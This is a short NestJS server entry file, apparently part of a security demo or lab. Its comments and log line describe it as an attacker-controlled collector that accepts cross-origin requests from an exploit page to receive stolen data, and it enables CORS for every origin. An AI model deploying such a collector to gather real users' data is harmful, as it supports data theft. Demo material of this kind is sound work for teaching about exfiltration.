import { NestFactory } from '@nestjs/core';
import { Logger } from '@nestjs/common';
import { AppModule } from './app.module';

async function bootstrap() {
  const app = await NestFactory.create(AppModule);

  // The attacker fully controls this server, so it happily accepts cross-origin
  // requests from the exploit page to receive the stolen data.
  app.enableCors({ origin: '*' });

  const port = parseInt(process.env.PORT || '9000', 10);
  await app.listen(port, '0.0.0.0');

  new Logger('Collector').log(`Attacker collector listening on :${port}`);
}
bootstrap();
